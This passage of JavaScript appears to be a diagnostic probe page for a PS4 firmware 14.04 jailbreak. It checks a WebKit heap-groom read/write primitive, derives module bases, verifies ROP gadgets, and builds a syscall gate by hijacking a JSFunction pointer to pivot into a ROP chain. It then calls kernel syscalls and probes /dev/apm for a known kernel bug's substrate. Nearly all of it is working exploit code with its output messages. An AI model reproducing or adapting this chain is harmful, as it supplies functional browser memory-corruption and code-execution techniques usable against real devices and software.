          const row = attemptRows[attemptRows.length - 1];
          if (row && row.len === null && l) row.len = "0x" + l[1];
        } else if (/SETUP-THREW|ADDROF-FAIL/i.test(t)) {
          const row = attemptRows[attemptRows.length - 1];
          if (row && row.len === null) row.len = t.toLowerCase();
        }

        const keep =
          params.get("verbose") === "1" ||
          /FAIL|ERROR|THREW|RETRY|ABORT|PASS|OK|MISS|MOVE|GIVE-UP|BARRIER|PLACEMENT|COMPOS|ATTEMPT-START/i.test(t);
        if (keep) {
          say("    " + t + (a != null ? " [" + a + "]" : "") + (d ? "  " + d : ""));
        }
      },
    });
  } catch (e) {
    say("    establishPrimitive threw: " + (e && e.message ? e.message : e));
    say("");
    if (lastCompositionMiss) {
      /*
          history.state came back, the length was wrong, and the loop said the
          retry was safe -- it just had no attempt left to spend. That is a
          different animal from a throw, and the detail line carries the three
          numbers that say how far off the placement was.
      */
      const m = /-len=0x([0-9a-f]+)-want=0x([0-9a-f]+)-refs=(\w+)-slot0=(\w+)/i.exec(
        lastCompositionMiss,
      );
      say("    The groom missed, and it said so cleanly: history.state returned");
      say("    a real array, the length was not the one a landed groom produces,");
      say("    and retry-safe was true. No exception, no dead process.");
      if (m) {
        const got = parseInt(m[1], 16) >>> 0;
        const want = parseInt(m[2], 16) >>> 0;
        say("");
        say("      got   0x" + got.toString(16) + "  (" + got + ")");
        say("      want  0x" + want.toString(16) + "  (" + want + ")");
        say("      refs  " + m[3] + "   slot0 " + m[4]);
        if (got === 0x10000) {
          say("");
          say("    got 0x10000 is the graph that was stored, handed straight back.");
          say("    Every attempt rebuilt the groom and every one of them missed");
          say("    the same way, at every documented geometry. That is a sweep,");
          say("    not one unlucky draw.");
        } else if (got === 0) {
          say("");
          say("    A length of zero means the read landed on zeroed memory: the");
          say("    buffer was freed and nothing had been placed in it yet. The");
          say("    predecessor is landing one allocation too late.");
        } else {
          say("");
          say("    A length that is neither the stored graph nor zero means the");
          say("    read landed on something -- just not the predecessor. The");
          say("    placement is close.");
        }
      }
      say("");
      say("    ?attempts=N spends more tries in this same load. Each one rebuilds");
      say("    the full groom, so the process carries the garbage from all of");
      say("    them; eight draws is what the reference host asks for on the");
      say("    firmware where this primitive is known to land.");
    } else if (lastThrow && /deserialize/i.test(lastThrow)) {
      /*
          The exception text this build was written to surface, and it names
          something narrower than a heap miss: history.state threw before the
          carrier was ever read, which is the placement the groom exists to
          arrange. The serialised buffer was reclaimed by something that is not
          the predecessor, so the deserialiser rejected the bytes.
      */
      say("    That is history.state failing to deserialise, not an allocation");
      say("    failure. The throw came before the carrier was read, so the");
      say("    serialised history buffer was reclaimed by something other than");
      say("    the predecessor and the deserialiser refused the bytes.");
      say("");
      say("    Stage 0c runs that same round trip on an idle heap, before any");
      say("    groom. If it printed OK there, the serialiser is fine and this is");
      say("    placement: tune ?g=slab: or ?g=pred:, one per run. If stage 0c");
      say("    failed too, the ladder in it names the size ceiling.");
    } else {
      say("    A placement failure is a heap-layout miss, not a refusal to");
      if (measured) {
        say("    allocate. Stage 0d measured " + mb(available) + " free and the");
        say("    groom needs " + mb(NEED_BYTES) + ", so there was room for the");
        say("    allocations themselves. What missed is where they landed.");
      } else {
        say("    allocate. Stage 0d was skipped (?preflight=0), so there is no");
        say("    free-memory figure for this run. The groom needs " +
          mb(NEED_BYTES) + ".");
        say("    What missed, assuming it fit, is where the allocations landed.");
      }
      say("");
      say("    The usual cause is a web process carrying earlier runs: each one");
      say("    leaves a 0x50001-slot array and 65534 filler objects behind, and");
      say("    nothing a page can do reclaims them. The garbage survives a");
      say("    reload because the process does.");
      say("");
      say("    Hold PS, Close Application, reopen the browser, load this page");
      say("    once. Not a reboot -- the application going away is what frees");
      say("    the process.");
    }
    say("");
    say("------------------------------ report ------------------------------");
    say("  0e   " + aliasSummary.note);
    for (const row of attemptRows) {
      say(
        "  " +
          (row.geom + "            ").slice(0, 12) +
          " len=" + (row.len || "?"),
      );
    }
    say("--------------------------------------------------------------------");

    const copyOnly = aliasSummary.ran && !aliasSummary.aliased;
    if (copyOnly) {
      verdict(
        "PROBE-STATE-COPY",
        "history.state returned a copy; stage 1 cannot land on this build",
      );
    } else {
      verdict(
        "PROBE-PRIMITIVE-FAIL",
        "the primitive did not land in " +
          ATTEMPTS +
          " attempts across " +
          new Set(LADDER.slice(0, ATTEMPTS)).size +
          " geometries",
      );
    }
    return;
  }

  try {
    installWindowP(carrier, { promote: false });
  } catch (e) {
    say("    installWindowP threw: " + (e && e.message ? e.message : e));
    verdict("PROBE-PRIMITIVE-FAIL", "carrier built but window.p was refused");
    return;
  }

  const p = window.p;
  if (!p) {
    verdict("PROBE-PRIMITIVE-FAIL", "window.p was not installed");
    return;
  }

  say("    PAIR-STATUS state=" + pairStatus.state + " promoted=" + pairStatus.promoted);
  say("    PRIMITIVE-OK");

  /* -- stage 2: module bases ------------------------------------------- */

  let cell, nativeFn, webkitBase, errorFn, libkernelBase;
  try {
    cell = p.leakval(Math.expm1);
    nativeFn = p.read8(p.read8(cell.add32(0x18)).add32(off.wk_JSFunction_m_function));
    webkitBase = nativeFn.sub32(off.wk_expm1_builtin);
    errorFn = p.read8(webkitBase.add32(off.wk___imp___error));
    libkernelBase = errorFn.sub32(off.k__error);
  } catch (e) {
    say("    base derivation threw: " + (e && e.message ? e.message : e));
    verdict("PROBE-WEBKIT-MOVED", "the wk_ base chain no longer resolves");
    return;
  }

  const adjust = libkernelBase.low & 0x3fff;
  if (adjust !== 0) {
    libkernelBase = libkernelBase.sub32(adjust);
    say("    libkernel realigned by " + hex(adjust));
  }

  const aligned = (v) => v.hi > 0 && (v.low & 0x3fff) === 0;
  say("[2] webkitBase   " + webkitBase.toString());
  say("    libkernelBase " + libkernelBase.toString());

  if (!aligned(webkitBase) || !aligned(libkernelBase)) {
    verdict(
      "PROBE-WEBKIT-MOVED",
      "a module base is not on the 16 KiB grid -- wk_expm1_builtin or k__error moved",
    );
    return;
  }

  /* -- stage 3: the 15 WebKit gadgets ---------------------------------- */

  say("[3] verifying " + WEBKIT_GADGETS.length + " WebKit gadgets");

  const G = {};
  const moved = [];
  const gone = [];
  /*
      A local search only. If Sony recompiled WebKit the gadgets moved by more
      than this and the page will say GONE rather than spend a minute crawling
      the module through a byte-at-a-time read primitive.
  */
  const SEARCH_SPAN = 0x8000;

  for (let i = 0; i < WEBKIT_GADGETS.length; i++) {
    const nm = WEBKIT_GADGETS[i][0];
    const rva = WEBKIT_GADGETS[i][1];
    const pat = WEBKIT_GADGETS[i][2];
    const at = webkitBase.add32(rva);

    if (matches(p, at, pat)) {
      G[nm] = at;
      continue;
    }

    const r = relocate(p, webkitBase, rva, pat, SEARCH_SPAN);
    const unique = r.hits.length === 1 && concreteBytes(pat) >= 3;

    if (unique) {
      const nrva = r.hits[0];
      const delta = nrva - rva;
      moved.push({ name: nm, from: rva, to: nrva, delta: delta });
      say(
        "    GADGET-MOVED " + nm +
          "  table=" + hex(rva) +
          " real=" + hex(nrva) +
          " delta=" + (delta >= 0 ? "+" : "") + hex(Math.abs(delta)),
      );
      /* still usable this run -- the address is verified, just different */
      G[nm] = webkitBase.add32(nrva);
    } else {
      gone.push({ name: nm, why: r.why || r.hits.length + " candidate(s)" });
      say("    GADGET-GONE  " + nm + "  table=" + hex(rva) + "  " + (r.why || r.hits.length + " candidate(s)"));
    }
  }

  say("    " + Object.keys(G).length + "/" + WEBKIT_GADGETS.length + " usable");

  if (gone.length) {
    verdict(
      "PROBE-WEBKIT-MOVED",
      gone.length + " gadget(s) unaccounted for -- the WebKit build changed",
    );
    return;
  }

  if (moved.length) {
    say("");
    say("    corrected table -- paste this into ps4_offsets.js under PS4[\"14.04\"]:");
    for (let i = 0; i < moved.length; i++) {
      const m = moved[i];
      say("      " + m.name + "  " + hex(m.to) + "   (was " + hex(m.from) + ")");
    }
    say("");
    say("    every moved gadget was verified at its new address this run,");
    say("    so the rest of this page proceeds on verified addresses.");
  }

  /* -- stage 4: the syscall gate --------------------------------------- */

  /*
      Build the ring-3 -> ring-0 door exactly as jb.js does: a JSFunction's
      m_function pointer is overwritten with gadget G0, which loads rdi from
      the object's butterfly. The butterfly is a fake cell whose first word is
      the address of a pivot buffer. Calling Math.expm1 on that object starts
      the ROP chain.

      Nothing here is new -- it is jb.js's machinery, reproduced so the probe
      can prove that syscalls are reachable on 14.04. Reaching them is what
      makes a kernel-bug hunt possible at all.
  */

  say("[4] building the syscall gate");

  const keepAlive = [];
  const S = {
    getuid: 24, getpid: 20, thr_self: 432, open: 5, close: 6,
  };

  function bufAddr(ab) {
    const c = p.leakval(ab);
    return p.read8(
      p.read8(c.add32(off.wk_ArrayBuffer_m_impl)).add32(
        off.wk_ArrayBuffer_m_contents_m_data,
      ),
    );
  }

  function put(dv, at, v) {
    if (typeof v === "number") {
      dv.setUint32(at, v >>> 0, true);
      dv.setUint32(at + 4, v < 0 ? 0xffffffff : 0, true);
    } else {
      dv.setUint32(at, v.low >>> 0, true);
      dv.setUint32(at + 4, v.hi >>> 0, true);
    }
  }

  const PB_SIZE = Math.max(0x28, (off.pivot_view_sp + 8 + 0xf) & ~0xf);
  const sb = new ArrayBuffer(0x20);
  const pb = new ArrayBuffer(PB_SIZE);
  const kb = new ArrayBuffer(0x2000);
  const fb = new ArrayBuffer(0x40);
  keepAlive.push(sb, pb, kb, fb);

  const M = {
    storeDv: new DataView(sb),
    pivotDv: new DataView(pb),
    stackDv: new DataView(kb),
    frameDv: new DataView(fb),
    stackU8: new Uint8Array(kb),
    frameU8: new Uint8Array(fb),
  };
  keepAlive.push(M.storeDv, M.pivotDv, M.stackDv, M.frameDv, M.stackU8, M.frameU8);
  M.S = bufAddr(sb);
  M.P = bufAddr(pb);
  M.K = bufAddr(kb);
  M.F = bufAddr(fb);

  put(M.storeDv, 0x00, G.G1);
  put(M.storeDv, 0x08, M.P);
  put(M.storeDv, 0x10, G.G3);
  put(M.storeDv, 0x18, G.G2);
  put(M.pivotDv, 0x00, M.P);
  put(M.pivotDv, 0x10, G.G5);
  put(M.pivotDv, 0x20, G.G4);

  const argGadget = [
    G.POP_RDI_RET,
    G.POP_RSI_RET,
    G.POP_RDX_RET,
    G.POP_RCX_RET,
    G.POP_R8_RET,
    G.POP_R9_RET,
  ];

  function layout(target, args) {
    M.stackU8.fill(0);
    M.frameU8.fill(0);
    const insts = [];
    for (let i = 0; i < args.length; ++i) {
      insts.push(argGadget[i]);
      insts.push(args[i]);
    }
    const targetIdx = insts.length;
    insts.push(target);
    insts.push(G.POP_RDI_RET);
    insts.push(M.F);
    insts.push(G.MOV_RDI_RAX_RET);
    insts.push(G.POP_RAX_RET);
    /* JSVALUE_UNDEFINED, the same pair jb.js leaves in rax after the call */
    insts.push(new int64(0x0a, 0xfffffff7));
    insts.push(G.LEAVE_RET);

    let at = 0x2000 - 8 * insts.length;
    if (((M.K.low + at + 8 * targetIdx) & 0xf) !== 0) at -= 8;
    for (let i = 0; i < insts.length; ++i) put(M.stackDv, at + 8 * i, insts[i]);
    put(M.pivotDv, off.pivot_view_sp, M.K.add32(at));
  }

  const mainMf = p.read8(cell.add32(0x18)).add32(off.wk_JSFunction_m_function);
  const mainOrig = p.read8(mainMf);
  const pivotObj = {};
  keepAlive.push(pivotObj);
  const pivotCell = p.leakval(pivotObj);
  p.write8(mainMf, G.G0);

  function callAddr(target, args) {
    layout(target, args);
    const saved = p.read8(pivotCell);
    p.write8(pivotCell, M.S);
    Math.expm1(pivotObj);
    p.write8(pivotCell, saved);
    return {
      lo: M.frameDv.getUint32(0, true),
      hi: M.frameDv.getUint32(4, true),
      i32: M.frameDv.getUint32(0, true) | 0,
    };
  }

  /* -- stage 5: resolve the syscall stubs ------------------------------ */

  /*
      PS4 libkernel's syscall wrappers are `mov rax, imm32 ; mov r10, rcx ;
      syscall` -- twelve bytes. The offset table already records where a few
      dozen of them live (k_stubs), and upstream seeds from that table rather
      than sweeping memory for them.

      So does this page now. Two earlier builds swept 0x40000 of libkernel
      looking for stubs and took the web process down both times with "not
      enough free system memory". That message is not an allocation failure:
      the primitive only checks that an address is canonical, never that it is
      mapped, so a sweep that runs off the end of the module is a dead process
      with no exception and no report to read.

      Five verified reads cost nothing and risk nothing. The base is still
      proven rather than assumed -- if the derived base is wrong, every stub
      RVA lands on different bytes and every match fails.

      ?census=1 turns the sweep back on for anyone who wants the full list.
  */

  function stubMatches(base, rva, num) {
    let v;
    try {
      v = p.read8(base.add32(rva));
    } catch (e) {
      return false;
    }
    /* 48 c7 c0 <imm32> 49 -- mov rax, imm32 ; mov r10, rcx */
    if ((v.low & 0x00ffffff) !== 0xc0c748) return false;
    if (v.hi >>> 24 !== 0x49) return false;
    return (((v.low >>> 24) | ((v.hi & 0x00ffffff) << 8)) >>> 0) === num;
  }

  /*
      The sweep, kept for the opt-in census. Synchronous on purpose: upstream
      only yields to the event loop before the primitive is established, never
      while it is live. Yielding mid-primitive hands control back to the
      engine's GC with a forged object in play, and the two crashes both
      landed immediately after a yield.
  */
  function sweepStubs(base, start, len) {
    const found = [];
    const CHUNK = 0x1000;
    const CHECKPOINT_EVERY = 4; /* 0x4000 bytes -- fine enough to pin the edge */
    const end = start + len;
    for (let o = start; o < end; o += CHUNK) {
      const n = Math.min(CHUNK, end - o);
      if (o !== start && (o - start) % (CHUNK * CHECKPOINT_EVERY) === 0) {
        try {
          localStorage.setItem(
            CHECKPOINT_KEY,
            JSON.stringify({
              phase: "scan",
              base: base.toString(),
              o: o,
              stubs: found.length,
            }),
          );
        } catch (e) {
          /* storage unavailable -- the sweep still runs, we just lose the edge */
        }
      }
      let buf;
      try {
        buf = readBlock(p, base.add32(o), n);
      } catch (e) {
        return { found: found, stoppedAt: o, why: e && e.message };
      }
      for (let i = 0; i + 12 <= n; i++) {
        if (buf[i] !== 0x48 || buf[i + 1] !== 0xc7 || buf[i + 2] !== 0xc0) continue;
        if (buf[i + 7] !== 0x49 || buf[i + 8] !== 0x89 || buf[i + 9] !== 0xca) continue;
        if (buf[i + 10] !== 0x0f || buf[i + 11] !== 0x05) continue;
        const num =
          buf[i + 3] | (buf[i + 4] << 8) | (buf[i + 5] << 16) | (buf[i + 6] << 24);
        let seen = false;
        for (let k = 0; k < found.length; k++) {
          if (found[k][0] === num) {
            seen = true;
            break;
          }
        }
        if (!seen) found.push([num, o + i]);
      }
    }
    return { found: found, stoppedAt: null, why: null };
  }

  /*
      Two things have to be right for a stub to resolve: the base, and the RVA
      table. Both are candidates rather than assumptions.

      The base: k__error is inherited from 13.52, so if it moved the derived
      base is off by the difference.

      The RVA table: 14.00 deliberately blanks k_stubs (libkernel's layout
      changed enough there that the 13.52 RVAs stop being trustworthy), and
      14.02 inherits the blank through Object.assign. So on this firmware
      off.k_stubs is undefined and seeding from it resolves nothing. The 13.52
      table is still the best prior available -- but every entry is verified
      byte-for-byte against live memory before it is used, so a stale RVA costs
      one failed read, not a wrong call.
  */
  const stubTables = [];
  if (off.k_stubs) stubTables.push(["native", off.k_stubs]);
  if (PS4["13.52"] && PS4["13.52"].k_stubs && PS4["13.52"].k_stubs !== off.k_stubs)
    stubTables.push(["13.52", PS4["13.52"].k_stubs]);
  if (!stubTables.length) {
    say("    no stub table in the offset data at all -- nothing to seed from");
    verdict("PROBE-SYSCALL-FAIL", "offset tables carry no k_stubs entry");
    return;
  }

  const wanted = Object.keys(S);
  const bases = [];
  if (adjust !== 0) bases.push(["realigned", libkernelBase]);
  bases.push(["raw", errorFn.sub32(off.k__error)]);

  let stubs = new Map();
  let usedBase = libkernelBase;
  let usedTable = null;

  for (let t = 0; t < stubTables.length; t++) {
    const tableName = stubTables[t][0];
    const table = stubTables[t][1];
    for (let b = 0; b < bases.length; b++) {
      const baseName = bases[b][0];
      const base = bases[b][1];
      const found = new Map();
      const missing = [];
      for (let k = 0; k < wanted.length; k++) {
        const name = wanted[k];
        const num = S[name];
        const rva = table[num];
        if (rva === undefined) {
          missing.push(name + ":no-entry");
          continue;
        }
        if (stubMatches(base, rva, num)) found.set(num, rva);
        else missing.push(name);
      }
      say(
        "    " + tableName + " table, " + baseName + " base " + base.toString() +
          " -> " + found.size + "/" + wanted.length + " verified" +
          (missing.length ? "  missing: " + missing.join(",") : ""),
      );
      if (found.size > stubs.size) {
        stubs = found;
        usedBase = base;
        usedTable = tableName;
      }
      /* every stub the gate needs, verified -- this pair is proven, stop here */
      if (stubs.size === wanted.length) break;
    }
    if (stubs.size === wanted.length) break;
  }

  libkernelBase = usedBase;
  say(
    "    using " + libkernelBase.toString() + ", " + stubs.size + " stubs verified" +
      (usedTable ? " (rva table: " + usedTable + ")" : ""),
  );
  saveStubs(stubs);

  /*
      The hardware run that produced 0/5 settled something worth writing down:
      the base is right, the RVAs moved. libkernel on 14.04 kept its address
      and rearranged its guts, which is exactly why PS4["14.00"] blanked
      k_stubs instead of inheriting 13.52's.

      So seeding is the cheap path, not the only path. When it comes up short,
      afterglow's own resolver runs -- and it is afterglow's because it is the
      one that has actually worked, on every firmware from 11.00 to 14.02.

      afterglow walks libkernel in 16-byte steps and reads eight bytes at each
      step (afterglow.js, seedStubs). The stub encoding is
      48 c7 c0 <nr32> 49 89 ca 0f 05, so the number is legible in the first
      eight bytes and the rest of the instruction is never needed. Its
      per-firmware bound is k_scan_stage1, and k_scan_stage1 is 0x40000 on
      every entry in every table in the lineage.

      That bound matters, because this page had been treating 0x30000 as a
      mapping edge. It is not. The run that died at 0x30000 did so with "There
      is not enough free system memory" -- it was the block sweep's own buffers
      running the process out of room, and a memory death was read as an
      unmapped page. afterglow reads past 0x30000 on 14.02 with no buffer at
      all and survives.

      A stepped read allocates nothing. That is the whole reason it is the
      right shape here: 16384 reads of eight bytes, no ArrayBuffer, no pooled
      block, nothing for the GC to keep.
  */
  const SCAN_LIMIT = off.k_scan_stage1 || 0x40000;

  function stepScanStubs(base, limit) {
    const found = new Map();
    const need = new Set();
    for (let k = 0; k < wanted.length; k++) {
      const num = S[wanted[k]];
      if (stubs.get(num) === undefined) need.add(num);
    }
    if (!need.size) return { found: found, read: 0, stoppedAt: null, why: null };

    let o = 0;
    for (; o < limit; o += 16) {
      let q;
      try {
        q = p.read8(base.add32(o));
      } catch (e) {
        return { found: found, read: o, stoppedAt: o, why: e && e.message };
      }
      /* 48 c7 c0 <imm32> 49 -- mov rax, imm32 ; mov r10, rcx */
      if ((q.low & 0x00ffffff) !== 0xc0c748) continue;
      if (q.hi >>> 24 !== 0x49) continue;
      const num = ((q.low >>> 24) | ((q.hi & 0x00ffffff) << 8)) >>> 0;
      if (!need.has(num)) continue;
      found.set(num, o);
      need.delete(num);
      if (!need.size) break;
    }
    return { found: found, read: o, stoppedAt: null, why: null };
  }

  /*
      If an earlier run got a census before it died, say so before spending a
      sweep to rediscover it. The numbers are not reused -- the bytes are read
      fresh and verified -- but knowing they were found once means a second run
      that finds nothing is a real signal rather than a repeat of a guess.
  */
  const priorCensus = loadStubs();
  if (priorCensus) {
    say(
      "    previous run saved " + priorCensus.stubs.length + " stubs (build " +
        priorCensus.build + ") before it stopped",
    );
  }

  /* what the last run managed before it died, if it died in the sweep */
  try {
    const prev = localStorage.getItem(CHECKPOINT_KEY);
    if (prev) {
      const c = JSON.parse(prev);
      if (c && c.phase === "scan") {
        say(
          "    previous run died sweeping at offset " + hex(c.o) +
            " with " + c.stubs + " stubs -- that is the mapping edge",
        );
      } else if (c && c.phase === "done") {
        say("    previous run finished its sweep (" + c.stubs + " stubs) and died after");
        say("    so the crash was downstream of the sweep, not the window");
      }
    }
  } catch (e) {
    /* no storage, or a corrupt entry -- not worth failing a run over */
  }

  function runStepScan(base, limit, label) {
    say("");
    say(
      "    step scan (" + label + "): " + hex(limit) + " bytes from " +
        base.toString() + " in 16-byte steps",
    );
    const r = stepScanStubs(base, limit);
    let added = 0;
    r.found.forEach(function (rva, num) {
      if (!stubs.has(num)) {
        stubs.set(num, rva);
        added++;
      }
    });
    say(
      "    " + r.found.size + " found, " + added + " new, total now " + stubs.size +
        (r.stoppedAt !== null ? ", stopped at " + hex(r.stoppedAt) : "") +
        (r.why ? " (" + r.why + ")" : ""),
    );
    saveStubs(stubs);
    try {
      localStorage.setItem(
        CHECKPOINT_KEY,
        JSON.stringify({ phase: "done", stubs: stubs.size }),
      );
    } catch (e) {
      /* nothing to do */
    }
    return r;
  }

  if (stubs.size < wanted.length) {
    /*
        One pass for everything still missing, not one pass per number, and
        the same bound afterglow uses. If the stubs are not inside 0x40000 of
        libkernel then they are not libkernel stubs, and a wider walk would
        only be a slower way to reach an unmapped page.
    */
    runStepScan(libkernelBase, SCAN_LIMIT, "afterglow bound");

    /*
        The stepped walk assumes what afterglow assumes: that a stub starts on
        a 16-byte boundary. That has held on every firmware afterglow supports,
        but it has never been checked on 14.04, and a missed stub here is a
        syscall the gate cannot prove. So when the walk comes up short the
        block sweep runs over the same window -- it steps a byte at a time and
        cannot be defeated by alignment.

        The block sweep is safe now for a reason that was not true when it last
        killed a process: readBlock keeps one pooled buffer for the whole run
        instead of allocating 4 KB per chunk. 64 chunks of 4 KB reuse a single
        ArrayBuffer, so the sweep costs no more memory than the stepped walk.
    */
    if (stubs.size < wanted.length) {
      say("");
      say("    step scan short -- block sweep over the same window");
      const r = sweepStubs(libkernelBase, 0, SCAN_LIMIT);
      for (let k = 0; k < r.found.length; k++) {
        if (!stubs.has(r.found[k][0])) stubs.set(r.found[k][0], r.found[k][1]);
      }
      say(
        "    " + r.found.length + " in the block sweep, total now " + stubs.size +
          (r.stoppedAt !== null ? ", stopped at " + hex(r.stoppedAt) : ""),
      );
      saveStubs(stubs);
    }
  }

  if (!stubs.size) {
    say("    no stub found by seeding or by sweeping -- libkernel is not here");
    verdict("PROBE-SYSCALL-FAIL", "no syscall stub found at either candidate base");
    return;
  }

  /*
      The RVAs that actually resolved are the table fix. Printing them in a
      paste-ready shape means the next build seeds from a correct table and
      never has to sweep at all.
  */
  {
    const resolved = [];
    for (let k = 0; k < wanted.length; k++) {
      const name = wanted[k];
      const num = S[name];
      const rva = stubs.get(num);
      if (rva !== undefined) resolved.push([name, num, rva]);
    }
    if (resolved.length) {
      say("");
      say("    resolved stubs -- paste into ps4_offsets.js under PS4[\"14.04\"]:");
      say("      k_stubs: {");
      for (let k = 0; k < resolved.length; k++) {
        say(
          "        " + resolved[k][1] + ": 0x" + resolved[k][2].toString(16) +
            ",  // " + resolved[k][0],
        );
      }
      say("      },");
    }
    if (resolved.length < wanted.length) {
      const missing = [];
      for (let k = 0; k < wanted.length; k++) {
        if (stubs.get(S[wanted[k]]) === undefined) missing.push(wanted[k]);
      }
      say("    still missing: " + missing.join(", "));
    }
  }

  /*
      ?census=1 sweeps even when seeding already resolved everything, which is
      only useful when the full syscall list is wanted rather than the five the
      gate needs.
  */
  if (params.get("census") === "1") {
    /*
        The census keeps the block sweep. It is a diagnostic, not the gate
        path: it wants every syscall number libkernel exposes, which means
        reading far more than the 0x40000 the stepped walk bounds itself to,
        and 4 KB blocks are an order of magnitude fewer calls than 16-byte
        steps. The memory that makes the block sweep a bad idea on the gate
        path is affordable when it is the only thing running.
    */
    const scanLen = (function () {
      const q = parseInt(params.get("scan") || "", 16);
      if (q > 0 && q <= 0x100000) return q;
      return 0x30000;
    })();
    say("");
    say("    census requested -- block sweep, " + hex(scanLen) + " bytes");
    const r = sweepStubs(libkernelBase, 0, scanLen);
    for (let k = 0; k < r.found.length; k++) {
      if (!stubs.has(r.found[k][0])) stubs.set(r.found[k][0], r.found[k][1]);
    }
    say(
      "    " + r.found.length + " stubs in the census, total now " + stubs.size +
        (r.stoppedAt !== null ? ", stopped at " + hex(r.stoppedAt) : ""),
    );
    saveStubs(stubs);
  }

  /* -- stage 6: prove the gate ----------------------------------------- */

  say("[6] calling through the gate");
  let syscallOk = 0;
  for (const name in S) {
    const num = S[name];
    const at = stubs.get(num);
    if (at === undefined) {
      say("    " + name + " (" + num + ") -- no stub present");
      continue;
    }
    try {
      const r = callAddr(libkernelBase.add32(at), []);
      say(
        "    " + name + " (" + num + ") = " + r.i32 +
          "   [" + hex(r.lo) + " " + hex(r.hi) + "]",
      );
      syscallOk++;
    } catch (e) {
      say("    " + name + " (" + num + ") threw: " + (e && e.message));
    }
  }

  /* -- the census ------------------------------------------------------- */

  const nums = Array.from(stubs.keys()).sort((a, b) => a - b);
  say("");
  say("[7] reachable syscall numbers (" + nums.length + ")");
  {
    let row = "";
    for (let i = 0; i < nums.length; i++) {
      row += (nums[i] < 100 ? " " : "") + (nums[i] < 10 ? " " : "") + nums[i] + " ";
      if ((i + 1) % 16 === 0) {
        say("    " + row);
        row = "";
      }
    }
    if (row) say("    " + row);
  }

  const interesting = [
    [5, "open"], [6, "close"], [54, "ioctl"], [74, "mprotect"],
    [97, "socket"], [105, "setsockopt"], [202, "sysctl"], [362, "kqueue"],
    [363, "kevent"], [432, "thr_self"], [477, "mmap"],
    [487, "cpuset_getaffinity"], [488, "cpuset_setaffinity"],
    [592, "dynlib_get_list"], [593, "dynlib_get_info"],
  ];
  say("");
  say("    named ones present:");
  for (let i = 0; i < interesting.length; i++) {
    const n = interesting[i][0];
    say(
      "      " + (stubs.has(n) ? "yes " : "NO  ") +
        interesting[i][1] + " (" + n + ")",
    );
  }

  /* -- stage 8: is the apm substrate still there? ---------------------- */

  /*
      Afterglow's bug lives in /dev/apm, a cloning device node: every open()
      makes a new numbered unit with its own cdev clone, and the free comes
      from closing a SECOND descriptor on the same unit.

      This stage opens each node exactly once and closes it again. That is the
      safe shape -- no second descriptor exists, so no free is triggered, no
      kqueue is armed, nothing is reclaimed. It only answers whether the
      substrate Afterglow needs is still present on this firmware.

      Yes  -> 14.04 may be a table port after all, and the apm bug is the
              first thing to test rather than the last.
      No   -> the bug is gone and a fresh one has to be found; the syscall
              census above is where that hunt starts.
  */

  say("");
  say("[8] apm substrate (single open per node, no trigger)");

  function cstr(s) {
    const ab = new ArrayBuffer(s.length + 1);
    const u8 = new Uint8Array(ab);
    for (let i = 0; i < s.length; i++) u8[i] = s.charCodeAt(i) & 0xff;
    u8[s.length] = 0;
    keepAlive.push(ab, u8);
    return bufAddr(ab);
  }

  function syscallAt(num, args) {
    const rva = stubs.get(num);
    if (rva === undefined) return null;
    return callAddr(libkernelBase.add32(rva), args);
  }

  let apmBase = null;
  let apmUnits = 0;
  let apmNote = "";

  if (!stubs.has(S.open) || !stubs.has(S.close)) {
    apmNote = "open/close stubs absent -- cannot test";
  } else {
    const r = syscallAt(S.open, [cstr("/dev/apm"), 0, 0]);
    if (r === null) {
      apmNote = "no open stub";
    } else if (r.i32 < 0) {
      apmNote = "open(/dev/apm) refused, rv=" + r.i32;
    } else {
      apmBase = r.i32;
      for (let u = 0; u < 8; u++) {
        const rr = syscallAt(S.open, [cstr("/dev/apm" + u), 0, 0]);
        if (rr !== null && rr.i32 >= 0) {
          apmUnits++;
          syscallAt(S.close, [rr.i32]);
        }
      }
      syscallAt(S.close, [apmBase]);
      apmNote = "open(/dev/apm) = fd " + apmBase + ", " + apmUnits + "/8 units cloned";
    }
  }

  say("    " + apmNote);
  if (apmUnits > 0) {
    say("    VERDICT: /dev/apm still clones on this firmware.");
    say("    Afterglow's substrate is intact -- the apm bug is worth testing");
    say("    before assuming 14.04 needs a brand new one.");
  } else if (apmBase !== null) {
    say("    VERDICT: the node opens but did not clone in 0..7.");
  } else {
    say("    VERDICT: no substrate found by this probe. Not proof the bug is");
    say("    gone -- only that this path does not reach it from here.");
  }

  /* -- disarm ----------------------------------------------------------- */

  /*
      Everything that calls through the gate has run. Put the JSFunction back
      before anything else in this page can touch it -- an armed m_function
      with a stale pivot cell is a crash waiting for the next call.
  */
  try {
    p.write8(mainMf, mainOrig);
    say("");
    say("[9] m_function restored");
  } catch (e) {
    say("");
    say("[9] WARNING: could not restore m_function -- reload the page");
  }

  /* -- verdict --------------------------------------------------------- */

  say("");

  /*
      Two independent things can fail, and they mean different jobs:

        the gate   -- gadgets verified but no syscall returned. WebKit is
                      intact but libkernel is not where the table says, so
                      the base or the stub layout moved.
        the bug    -- the primitive itself did not land, caught at stage 1.

      A gadget that relocated is not a failure; it is the corrected offset,
      and the run reports it so the table can be updated.
  */
  const gadgetNote =
    moved.length === 0
      ? "15/15 gadgets at table addresses"
      : moved.length + " gadget(s) relocated and verified -- see corrected table above";

  if (syscallOk === 0) {
    verdict(
      "PROBE-SYSCALL-FAIL",
      "primitive landed and " + gadgetNote + ", but no syscall returned -- " +
        "libkernel base or stub layout moved",
    );
  } else {
    verdict(
      "PROBE-PASS",
      "primitive landed, " + gadgetNote + ", " + syscallOk + " syscalls called, " +
        "apm " + (apmUnits > 0 ? "clones (" + apmUnits + "/8)" : "did not clone"),
    );
  }

  /* a clean run leaves nothing behind, including its breadcrumbs */
  try {
    localStorage.removeItem(CHECKPOINT_KEY);
  } catch (e) {
    /* nothing to do */
  }
}

main().catch(function (e) {
  say("");
  say("unhandled: " + (e && e.stack ? e.stack : e));
  verdict("PROBE-PRIMITIVE-FAIL", "threw before the gate was proven");
});
